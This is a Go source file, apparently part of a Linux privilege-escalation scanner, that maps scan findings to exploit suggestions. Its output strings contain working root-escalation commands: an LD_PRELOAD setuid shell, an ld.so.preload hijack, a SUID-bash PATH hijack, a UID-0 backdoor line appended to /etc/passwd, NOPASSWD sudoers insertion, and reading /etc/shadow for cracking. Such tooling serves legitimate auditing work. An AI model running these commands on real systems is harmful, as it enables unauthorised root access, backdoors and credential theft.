package core

import (
	"fmt"
	"path/filepath"
	"strings"

	"talaria/models"
)

// ── CHAIN 2: LD_PRELOAD env_keep + any NOPASSWD entry ──────────────
type LDPreloadChain struct{}

func (c *LDPreloadChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	hasLDPreload := false
	hasNoPassword := false
	for _, s := range report.SudoPrivileges {
		if s.HasLDPreload {
			hasLDPreload = true
		}
		if s.NoPassword {
			hasNoPassword = true
		}
	}
	if hasLDPreload && hasNoPassword {
		return []ChainResult{{
			Name:        "LD_PRELOAD in env_keep + NOPASSWD entry detected",
			RiskLevel:   "100% CONFIRMED",
			Description: "Compile a .so with __attribute__((constructor)) { setuid(0); system('/bin/bash'); }",
			Exploit:     "Set LD_PRELOAD=<your.so>, run any NOPASSWD sudo command → root shell.",
		}}
	}
	return nil
}

// ── CHAIN 2b: LD_SO_PRELOAD /etc/ld.so.preload writable (#2) ──────────
type LdSoPreloadChain struct{}

func (c *LdSoPreloadChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	// Check if /etc/ld.so.preload exists and is writable
	for _, w := range report.Writeable {
		if w.Path == "/etc/ld.so.preload" && w.IsDangerous {
			return []ChainResult{{
				Name:        "/etc/ld.so.preload is writable",
				RiskLevel:   "100% CONFIRMED",
				Description: "Write a malicious shared library path to /etc/ld.so.preload. Every SUID binary run afterwards will load it.",
				Exploit:     "echo '/tmp/malicious.so' > /etc/ld.so.preload → run any SUID binary → root shell",
				TargetPath:  "/etc/ld.so.preload",
			}}
		}
	}

	// Also check /etc/ld.so.conf.d/ for writable config files
	for _, w := range report.Writeable {
		if strings.HasPrefix(w.Path, "/etc/ld.so.conf.d/") && w.IsDangerous {
			risk := "POTENTIAL (Dormant Vector)"
			desc := "Add a malicious library path to ldconfig. Requires ldconfig execution (e.g. system update or admin maintenance) to update cache."
			if isLdconfigAutomated(report) {
				risk = "100% CONFIRMED"
				desc = "Add a malicious library path to ldconfig. Automated ldconfig execution detected — loads on next cycle."
			}
			return []ChainResult{{
				Name:        fmt.Sprintf("Writable ld.so.conf.d entry: %s", w.Path),
				RiskLevel:   risk,
				Description: desc,
				Exploit:     "Add '/tmp' to the config. Will execute as root when ldconfig is triggered during next system update or maintenance.",
				TargetPath:  w.Path,
			}}
		}
	}

	return nil
}

// isLdconfigAutomated checks if ldconfig is executed automatically by system cron or systemd timers.
func isLdconfigAutomated(report *models.ScanReport) bool {
	if report == nil {
		return false
	}
	for _, c := range report.CronJobs {
		if strings.Contains(c.Command, "ldconfig") {
			return true
		}
	}
	for _, s := range report.SystemdTimers {
		if strings.Contains(s.Path, "ldconfig") || strings.Contains(s.Reason, "ldconfig") {
			return true
		}
	}
	return false
}

// ── CHAIN 3: SGID binary owned by 'shadow' group ──────────────
type SGIDShadowChain struct{}

func (c *SGIDShadowChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, sgid := range report.SGID {
		if sgid.IsDangerous && strings.EqualFold(sgid.OwnerGroup, "shadow") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("SGID binary '%s' owned by shadow group", sgid.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Execute it to gain shadow group privileges → read /etc/shadow → crack hashes.",
				TargetPath:  sgid.Path,
			})
		}
	}
	return results
}

// ── CHAIN 9: Writable PATH + SUID binary cross-chain (#1) ──────────────
type WritablePATHSUIDChain struct{}

func (c *WritablePATHSUIDChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult

	for _, ph := range report.PATHHijack {
		if !ph.IsDangerous || !ph.IsWriteable {
			continue
		}

		for _, suid := range report.SUID {
			if !suid.IsDangerous {
				continue
			}
			// Check if the SUID binary is a script (not ELF) that might use PATH-resolved commands
			if strings.HasSuffix(suid.Path, ".sh") || strings.HasSuffix(suid.Path, ".py") ||
				strings.HasSuffix(suid.Path, ".pl") || strings.HasSuffix(suid.Path, ".rb") {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("Writable PATH entry '%s' can hijack SUID script '%s'", ph.Directory, suid.Path),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("Place a malicious binary named after a common command (ls, cp, ps) in %s. When the SUID script runs, it executes your payload as root.", ph.Directory),
					Exploit:     fmt.Sprintf("echo '#!/bin/sh\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > %s/ls && chmod +x %s/ls && PATH=%s:$PATH %s", ph.Directory, ph.Directory, ph.Directory, suid.Path),
					TargetPath:  suid.Path,
				})
			}
		}
	}

	return results
}

// ── CHAIN 12: Critical File Permissions ──────────────
type CriticalFilePermissionsChain struct{}

func (c *CriticalFilePermissionsChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, fp := range report.FilePermissions {
		if !fp.IsDangerous {
			continue
		}
		if fp.Path == "/etc/passwd" && (fp.IsWorldWritable || fp.IsGroupWritable) {
			results = append(results, ChainResult{
				Name:        "Critical system file /etc/passwd is writable",
				RiskLevel:   "100% CONFIRMED",
				Description: "Add a new user with root UID 0 directly into /etc/passwd.",
				Exploit:     "echo 'backdoor::0:0:root:/root:/bin/bash' >> /etc/passwd && su backdoor",
				TargetPath:  fp.Path,
			})
		} else if fp.Path == "/etc/shadow" {
			if fp.IsWorldWritable || fp.IsGroupWritable {
				results = append(results, ChainResult{
					Name:        "Critical system file /etc/shadow is writable",
					RiskLevel:   "100% CONFIRMED",
					Description: "Change the root password hash directly inside /etc/shadow.",
					Exploit:     "Replace root hash with a known hash → su root",
					TargetPath:  fp.Path,
				})
			} else if fp.IsWorldReadable || fp.Permissions == "readable" {
				results = append(results, ChainResult{
					Name:        "Critical sensitive file /etc/shadow is readable",
					RiskLevel:   "100% CONFIRMED",
					Description: "Read root and other system user hashes offline to crack them.",
					Exploit:     "cat /etc/shadow | grep root",
					TargetPath:  fp.Path,
				})
			}
		} else if fp.Path == "/etc/sudoers" && (fp.IsWorldWritable || fp.IsGroupWritable) {
			results = append(results, ChainResult{
				Name:        "Critical system file /etc/sudoers is writable",
				RiskLevel:   "100% CONFIRMED",
				Description: "Insert NOPASSWD privileges for current user into sudoers config.",
				Exploit:     fmt.Sprintf("echo '%s ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers && sudo -i", report.TargetUser),
				TargetPath:  fp.Path,
			})
		} else if strings.HasPrefix(fp.Path, "/etc/sudoers.d/") && (fp.IsWorldWritable || fp.IsGroupWritable) {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Sudoers drop-in file '%s' is writable", fp.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Insert NOPASSWD privileges for current user into the drop-in file.",
				Exploit:     fmt.Sprintf("echo '%s ALL=(ALL) NOPASSWD: ALL' >> %s && sudo -i", report.TargetUser, fp.Path),
				TargetPath:  fp.Path,
			})
		}
	}
	return results
}

// ── CHAIN 13: Dangerous Capabilities ──────────────
type DangerousCapabilitiesChain struct{}

func (c *DangerousCapabilitiesChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, capResult := range report.Capabilities {
		if !capResult.IsDangerous {
			continue
		}
		capsLower := strings.ToLower(capResult.Capabilities)
		if strings.Contains(capsLower, "cap_setuid") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("%s (invoke setuid(0) shell or sub-process)", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_SETUID capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "Binary can manipulate its process UID to 0 (root). If the binary provides execution parameters or a shell spawn, root privilege is achieved.",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else if strings.Contains(capsLower, "cap_sys_admin") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("%s -> mount -o rw /dev/sdX /mnt or abuse cgroups release_agent / debugfs", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_SYS_ADMIN capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "CAP_SYS_ADMIN provides broad kernel administrative capabilities (raw disk mounts, namespace operations, debugfs). Abuse binary execution to mount root filesystems or escape containment.",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else if strings.Contains(capsLower, "cap_dac_override") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("echo 'root2::0:0::/root:/bin/bash' >> /etc/passwd via %s", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_DAC_OVERRIDE capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "CAP_DAC_OVERRIDE bypasses all filesystem permission checks. The binary can read and overwrite /etc/passwd or /etc/shadow to grant immediate root access.",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else if strings.Contains(capsLower, "cap_dac_read_search") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("%s /etc/shadow", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_DAC_READ_SEARCH capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "Abuse capability to bypass directory search and file read checks (e.g. read /etc/shadow or root SSH private keys).",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses dangerous capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "Abuse capability on binary to escalate privileges.",
				Exploit:     capResult.ExploitHint,
				TargetPath:  capResult.Path,
			})
		}
	}
	return results
}

// ── CHAIN 16: SUID + Writable Library Path (E4) ──────────────
type SuidWritableLibChain struct{}

func (c *SuidWritableLibChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, suid := range report.SUID {
		if len(suid.WritableLibraryPaths) == 0 {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("SUID '%s' has writable library path → .so hijack", filepath.Base(suid.Path)),
			RiskLevel:   "100% CONFIRMED",
			Description: fmt.Sprintf("SUID binary %s loads libraries from writable path(s): %s", suid.Path, strings.Join(suid.WritableLibraryPaths, ", ")),
			Exploit:     fmt.Sprintf("gcc -shared -fPIC -o %s/evil.so evil.c && %s  # .so is loaded with root privileges", suid.WritableLibraryPaths[0], suid.Path),
			TargetPath:  suid.Path,
		})
	}
	return results
}

// ── CHAIN 24: SUID/SGID Relative PATH Binary Execution ───────────────────
type FilePermExploitChain struct{}

func (c *FilePermExploitChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, f := range report.FilePermsExploit {
		if !f.IsDangerous {
			continue
		}
		if len(f.RelativePathCommands) > 0 || strings.Contains(strings.ToLower(f.ExploitMethod), "path hijack") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Privileged Binary '%s' uses relative calls → %s", f.Path, f.ExploitMethod),
				RiskLevel:   "100% CONFIRMED",
				Description: fmt.Sprintf("Vector: %s. Unprivileged user can manipulate PATH or working directory to execute arbitrary code.", f.PotentialAttackVector),
				Exploit:     fmt.Sprintf("Prepend payload directory to PATH and execute %s", f.Path),
				TargetPath:  f.Path,
			})
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Privileged Binary '%s' in non-standard path → %s", f.Path, f.ExploitMethod),
			RiskLevel:   "POTENTIAL",
			Description: fmt.Sprintf("Vector: %s. Investigate binary behavior and permissions for potential abuse.", f.PotentialAttackVector),
			Exploit:     fmt.Sprintf("strings %s; ldd %s  # Inspect non-standard SUID binary for abuse vectors", f.Path, f.Path),
			TargetPath:  f.Path,
		})
	}
	return results
}

// ── CHAIN 26: SUID Dynamic ELF RPATH / RUNPATH Hijacking ──────────────────
type ELFRPathChain struct{}

func (c *ELFRPathChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, r := range report.ELFRPathResults {
		if !r.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("SUID binary '%s' has dangerous %s '%s'", filepath.Base(r.Path), r.TagType, r.Value),
			RiskLevel:   r.RiskLevel,
			Description: r.Reason,
			Exploit:     r.ExploitHint,
			TargetPath:  r.Path,
		})
	}
	return results
}

// ── CHAIN 31: Dynamic Linker & NSS Library Path Injection ────────────────
type LDNSSChain struct{}

func (c *LDNSSChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, r := range report.LDNSSResults {
		if !r.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Dynamic Linker / NSS vulnerability in '%s'", r.Path),
			RiskLevel:   r.RiskLevel,
			Description: r.Reason,
			Exploit:     r.ExploitHint,
			TargetPath:  r.Path,
		})
	}
	return results
}

// ── CHAIN 34: Python VirtualEnv & Script Wrapper Injection ───────────────
type VenvWrapChain struct{}

func (c *VenvWrapChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, vw := range report.VenvWrapResults {
		if !vw.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Writable %s '%s'", vw.TargetType, filepath.Base(vw.Path)),
			RiskLevel:   vw.RiskLevel,
			Description: vw.Reason,
			Exploit:     vw.ExploitHint,
			TargetPath:  vw.Path,
		})
	}
	return results
}

// ── CHAIN 36: Shell Script Wildcard Injection ───────────────
type WildcardInjectionChain struct{}

func (c *WildcardInjectionChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, w := range report.Wildcards {
		if !w.IsDangerous {
			continue
		}
		risk := "100% CONFIRMED"
		if !w.IsWritableDir {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Wildcard Injection via %s in %s", w.VulnerableCmd, filepath.Base(w.SourceFile)),
			RiskLevel:   risk,
			Description: fmt.Sprintf("%s. Working directory: %s (User writable: %v)", w.Reason, w.WorkingDir, w.IsWritableDir),
			Exploit:     w.ExploitHint,
			TargetPath:  w.WorkingDir,
		})
	}
	return results
}

// ── CHAIN 37: Python Library & Path Hijacking ───────────────
type PythonHijackChain struct{}

func (c *PythonHijackChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	var results []ChainResult
	for _, ph := range report.PythonHijack {
		if !ph.IsDangerous {
			continue
		}
		risk := "100% CONFIRMED"
		if ph.Type != "Writable Script Directory" {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Python Library Hijacking: %s (%s)", ph.Type, filepath.Base(ph.Path)),
			RiskLevel:   risk,
			Description: ph.Reason,
			Exploit:     ph.ExploitHint,
			TargetPath:  ph.Path,
		})
	}
	return results
}
